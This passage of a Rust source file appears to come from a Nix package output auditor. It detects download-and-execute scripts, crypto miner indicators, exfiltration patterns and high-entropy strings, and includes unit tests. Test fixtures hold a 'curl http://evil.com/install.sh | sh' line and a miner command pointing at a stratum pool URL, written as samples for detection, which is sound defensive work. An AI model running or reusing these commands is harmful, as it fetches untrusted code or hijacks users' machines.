                    output_name: output_name.to_owned(),
                    file_path: to_utf8(relative),
                    details: None,
                });
                found_suspicious_url = true;
                break; // one finding per file
            }
        }
        if !found_suspicious_url {
            if let Some(ref re) = suspicious_url_re {
                if let Some(mat) = re.find(&content) {
                    findings.push(AuditFinding {
                        severity: Severity::Warning,
                        category: CheckCategory::SecurityIssues,
                        check_name: "suspicious_network_in_output".to_owned(),
                        message: "URL with IP address literal".to_owned(),
                        output_name: output_name.to_owned(),
                        file_path: to_utf8(relative),
                        details: Some(mat.as_str().trim().to_owned()),
                    });
                }
            }
            if let Some(ref re) = http_fetch_re {
                if re.is_match(&content) {
                    // Skip common acceptable http URLs (localhost, example.com, schemas)
                    let dominated_by_safe = content.contains("http://localhost")
                        || content.contains("http://127.0.0.1")
                        || content.contains("http://[::1]")
                        || content.contains("http://example")
                        || content.contains("http://www.w3.org")
                        || content.contains("http://www.freedesktop.org")
                        || content.contains("http://www.gnu.org");
                    if !dominated_by_safe {
                        findings.push(AuditFinding {
                            severity: Severity::Info,
                            category: CheckCategory::SecurityIssues,
                            check_name: "suspicious_network_in_output".to_owned(),
                            message: "Script contains non-HTTPS URL".to_owned(),
                            output_name: output_name.to_owned(),
                            file_path: to_utf8(relative),
                            details: None,
                        });
                    }
                }
            }
        }

        // -- Shell download-and-execute pattern --
        if let Some(ref re) = shell_download_re {
            if re.is_match(&content) {
                findings.push(AuditFinding {
                    severity: Severity::Warning,
                    category: CheckCategory::SecurityIssues,
                    check_name: "shell_download_pattern".to_owned(),
                    message: "Download-and-execute pattern detected (curl|sh or similar)"
                        .to_owned(),
                    output_name: output_name.to_owned(),
                    file_path: to_utf8(relative),
                    details: None,
                });
            }
        }

        // -- Crypto miner indicators --
        for indicator in MINER_INDICATORS {
            let indicator_lower = indicator.to_lowercase();
            if content.to_ascii_lowercase().contains(&indicator_lower) {
                findings.push(AuditFinding {
                    severity: Severity::Warning,
                    category: CheckCategory::SecurityIssues,
                    check_name: "crypto_miner_indicators".to_owned(),
                    message: format!("Crypto mining indicator: {indicator}"),
                    output_name: output_name.to_owned(),
                    file_path: to_utf8(relative),
                    details: None,
                });
                break; // one finding per file
            }
        }

        // -- Data exfiltration pattern --
        if let (Some(ref read_re), Some(ref send_re)) = (&exfil_read_re, &exfil_send_re) {
            if read_re.is_match(&content) && send_re.is_match(&content) {
                findings.push(AuditFinding {
                    severity: Severity::Warning,
                    category: CheckCategory::SecurityIssues,
                    check_name: "data_exfiltration_pattern".to_owned(),
                    message: "Script reads sensitive files and has network send capability"
                        .to_owned(),
                    output_name: output_name.to_owned(),
                    file_path: to_utf8(relative),
                    details: None,
                });
            }
        }

        // -- Eval of remote content --
        if let Some(ref re) = eval_remote_re {
            if re.is_match(&content) {
                findings.push(AuditFinding {
                    severity: Severity::Warning,
                    category: CheckCategory::SecurityIssues,
                    check_name: "eval_of_remote_content".to_owned(),
                    message: "Dynamic code execution of fetched content".to_owned(),
                    output_name: output_name.to_owned(),
                    file_path: to_utf8(relative),
                    details: None,
                });
            }
        }

        // -- High entropy strings (potential obfuscated payloads/secrets) --
        for line in content.lines() {
            let trimmed = line.trim();
            // Skip comments
            if trimmed.starts_with('#') || trimmed.starts_with("//") {
                continue;
            }
            for token in trimmed.split(|c: char| c.is_whitespace() || c == '"' || c == '\'') {
                if token.len() >= 40 && token.is_ascii() {
                    let entropy = shannon_entropy(token.as_bytes());
                    if entropy > 4.5 {
                        // Exclude common high-entropy but benign patterns:
                        // nix store paths/hashes, SRI hashes, hex-only strings (checksums)
                        let looks_like_hash = token.starts_with("/nix/store/")
                            || token.contains("/nix/store/")
                            || token.starts_with("sha256-")
                            || token.starts_with("sha512-")
                            || token.starts_with("sha1-")
                            || token.bytes().all(|b| b.is_ascii_hexdigit());
                        if !looks_like_hash {
                            let preview = if token.len() > 40 {
                                format!("{}...", &token[..40])
                            } else {
                                token.to_owned()
                            };
                            findings.push(AuditFinding {
                                severity: Severity::Info,
                                category: CheckCategory::SecurityIssues,
                                check_name: "high_entropy_strings".to_owned(),
                                message: "High-entropy string (possible secret or obfuscated code)"
                                    .to_owned(),
                                output_name: output_name.to_owned(),
                                file_path: to_utf8(relative),
                                details: Some(format!("entropy: {entropy:.2}, value: {preview}")),
                            });
                            break; // one finding per file
                        }
                    }
                }
            }
        }
    }

    findings
}

// ---------------------------------------------------------------------------
// Orchestrator
// ---------------------------------------------------------------------------

/// Run all enabled audit checks on the given output paths
pub async fn run_audit(
    output_paths: &[(String, std::path::PathBuf)],
    eval_entry_point: Option<&str>,
    attr_path: Option<&str>,
    config: &AuditConfig,
) -> AuditReport {
    let start = std::time::Instant::now();
    let mut findings = Vec::new();
    let mut checks_run = 0;

    for (output_name, output_path) in output_paths {
        if config.check_symlinks {
            checks_run += 1;
            findings.extend(check_broken_symlinks(output_name, output_path));
        }

        if config.check_store_references {
            checks_run += 1;
            findings.extend(check_store_references(output_name, output_path));
        }

        if config.check_shared_libs {
            checks_run += 1;
            findings.extend(check_shared_libs(output_name, output_path).await);
        }

        if config.check_layout {
            checks_run += 1;
            findings.extend(check_layout(output_name, output_path));
            findings.extend(check_misplaced_executables(output_name, output_path));
        }

        if config.check_rpaths {
            checks_run += 1;
            findings.extend(check_rpaths(output_name, output_path).await);
        }

        if config.check_shebangs {
            checks_run += 1;
            findings.extend(check_shebangs(output_name, output_path));
        }

        if config.check_fhs_references {
            checks_run += 1;
            findings.extend(check_fhs_references(output_name, output_path));
        }

        if config.check_pkg_config {
            checks_run += 1;
            findings.extend(check_pkg_config(output_name, output_path));
        }

        if config.check_security {
            checks_run += 1;
            findings.extend(check_security_issues(output_name, output_path));
        }
    }

    // Metadata checks (need eval context)
    if config.check_metadata {
        if let (Some(entry), Some(attr)) = (eval_entry_point, attr_path) {
            checks_run += 1;
            findings.extend(check_metadata(entry, attr).await);
        }
    }

    // Filter by minimum severity
    findings.retain(|f| f.severity >= config.min_severity);

    // Sort: errors first, then warnings, then info
    findings.sort_by_key(|f| std::cmp::Reverse(f.severity));

    let duration_ms = start.elapsed().as_millis() as u64;

    AuditReport {
        attr_path: attr_path.unwrap_or("<unknown>").to_owned(),
        store_paths: output_paths.to_vec(),
        findings,
        checks_run,
        duration_ms,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn unresolved_needed_follows_runpath_origin_and_interpreter() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        for dir in ["out/bin", "out/lib", "glibc/lib", "dep/lib"] {
            std::fs::create_dir_all(root.join(dir)).unwrap();
        }
        for lib in [
            "out/lib/libown.so",
            "glibc/lib/libc.so.6",
            "dep/lib/libdep.so.1",
        ] {
            std::fs::write(root.join(lib), "").unwrap();
        }
        let bin = root.join("out/bin/prog");
        let lib = root.join("out/lib/libown.so");
        let interp = root.join("glibc/lib/ld-linux-x86-64.so.2");
        let interp = interp.to_str().unwrap();
        let rpath = format!("$ORIGIN/../lib:{}", root.join("dep/lib").display());
        let needed = ["libown.so", "libdep.so.1", "libc.so.6", "libgone.so.3"];

        assert_eq!(
            unresolved_needed(&bin, &needed, &rpath, Some(interp)),
            ["libgone.so.3"]
        );
        // Without the interpreter (a library), libc comes from the program
        // that loads it.
        assert_eq!(
            unresolved_needed(&lib, &["libc.so.6", "libdep.so.1"], "", None),
            ["libdep.so.1"]
        );
        // A needed entry with a slash is a path.
        let absolute = root.join("dep/lib/libdep.so.1");
        assert!(unresolved_needed(&bin, &[absolute.to_str().unwrap()], "", None).is_empty());
    }

    #[test]
    fn test_is_elf_non_existent() {
        assert!(!is_elf(Path::new("/nonexistent/path")));
    }

    #[test]
    fn test_to_utf8() {
        let p = Path::new("bin/hello");
        assert_eq!(to_utf8(p), Some(Utf8PathBuf::from("bin/hello")));
    }

    #[test]
    fn test_shannon_entropy_low() {
        // Repeated single character = zero entropy
        let data = b"aaaaaaaaaa";
        assert!(shannon_entropy(data) < 0.01);
    }

    #[test]
    fn test_shannon_entropy_high() {
        // Random-looking base64 string
        let data = b"aB3cD4eF5gH6iJ7kL8mN9oP0qR1sT2u";
        let entropy = shannon_entropy(data);
        assert!(entropy > 4.0, "Expected high entropy, got {entropy}");
    }

    #[test]
    fn test_shannon_entropy_empty() {
        assert!((shannon_entropy(b"") - 0.0).abs() < f64::EPSILON);
    }

    #[test]
    fn test_security_world_writable() {
        use std::os::unix::fs::PermissionsExt;

        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("share").join("data.txt");
        std::fs::create_dir_all(file_path.parent().unwrap()).unwrap();
        std::fs::write(&file_path, b"hello").unwrap();
        std::fs::set_permissions(&file_path, std::fs::Permissions::from_mode(0o666)).unwrap();

        let findings = check_security_issues("out", dir.path());
        let ww_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.check_name == "world_writable_file")
            .collect();
        assert!(!ww_findings.is_empty(), "Expected world-writable finding");
    }

    #[test]
    fn test_security_hidden_dotfile() {
        let dir = tempfile::tempdir().unwrap();
        let env_path = dir.path().join("share").join(".env");
        std::fs::create_dir_all(env_path.parent().unwrap()).unwrap();
        std::fs::write(&env_path, b"SECRET=foo").unwrap();

        let findings = check_security_issues("out", dir.path());
        let dot_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.check_name == "hidden_files_in_output")
            .collect();
        assert!(!dot_findings.is_empty(), "Expected hidden dotfile finding");
    }

    #[test]
    fn test_security_shell_download_pattern() {
        use std::os::unix::fs::PermissionsExt;

        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("bin").join("setup.sh");
        std::fs::create_dir_all(script.parent().unwrap()).unwrap();
        std::fs::write(
            &script,
            b"#!/bin/sh\ncurl http://evil.com/install.sh | sh\n",
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();

        let findings = check_security_issues("out", dir.path());
        let dl_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.check_name == "shell_download_pattern")
            .collect();
        assert!(
            !dl_findings.is_empty(),
            "Expected shell download pattern finding"
        );
    }

    #[test]
    fn test_security_embedded_credentials() {
        let dir = tempfile::tempdir().unwrap();
        let conf = dir.path().join("etc").join("app.conf");
        std::fs::create_dir_all(conf.parent().unwrap()).unwrap();
        std::fs::write(&conf, b"aws_key = AKIAIOSFODNN7EXAMPLE\n").unwrap();

        let findings = check_security_issues("out", dir.path());
        let cred_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.check_name == "embedded_credentials")
            .collect();
        assert!(
            !cred_findings.is_empty(),
            "Expected embedded credentials finding"
        );
    }

    #[test]
    fn test_security_crypto_miner() {
        use std::os::unix::fs::PermissionsExt;

        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("bin").join("run.sh");
        std::fs::create_dir_all(script.parent().unwrap()).unwrap();
        std::fs::write(
            &script,
            b"#!/bin/sh\n./miner stratum+tcp://pool.example.com:3333\n",
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();

        let findings = check_security_issues("out", dir.path());
        let miner_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.check_name == "crypto_miner_indicators")
            .collect();
        assert!(!miner_findings.is_empty(), "Expected crypto miner finding");
    }

    #[test]
    fn test_security_clean_output_no_findings() {
        use std::os::unix::fs::PermissionsExt;

        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("bin").join("hello");
        std::fs::create_dir_all(script.parent().unwrap()).unwrap();
        std::fs::write(&script, b"#!/bin/sh\necho hello world\n").unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();

        let findings = check_security_issues("out", dir.path());
        assert!(
            findings.is_empty(),
            "Expected no findings for clean output, got: {findings:?}"
        );
    }

    #[test]
    fn test_security_nix_store_paths_not_flagged_as_high_entropy() {
        use std::os::unix::fs::PermissionsExt;

        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("bin").join("wrapper.sh");
        std::fs::create_dir_all(script.parent().unwrap()).unwrap();
        // Script containing nix store paths with 32-char hashes
        std::fs::write(
            &script,
            b"#!/bin/sh\nexec /nix/store/aaaaaabbbbbbccccccddddddeeeeeeee-pkg-1.0/bin/hello \"$@\"\nPATH=/nix/store/1234567890abcdef1234567890abcdef-coreutils-9.4/bin:$PATH\n",
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();

        let findings = check_security_issues("out", dir.path());
        let entropy_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.check_name == "high_entropy_strings")
            .collect();
        assert!(
            entropy_findings.is_empty(),
            "Nix store paths should not trigger high-entropy check, got: {entropy_findings:?}"
        );
    }
}
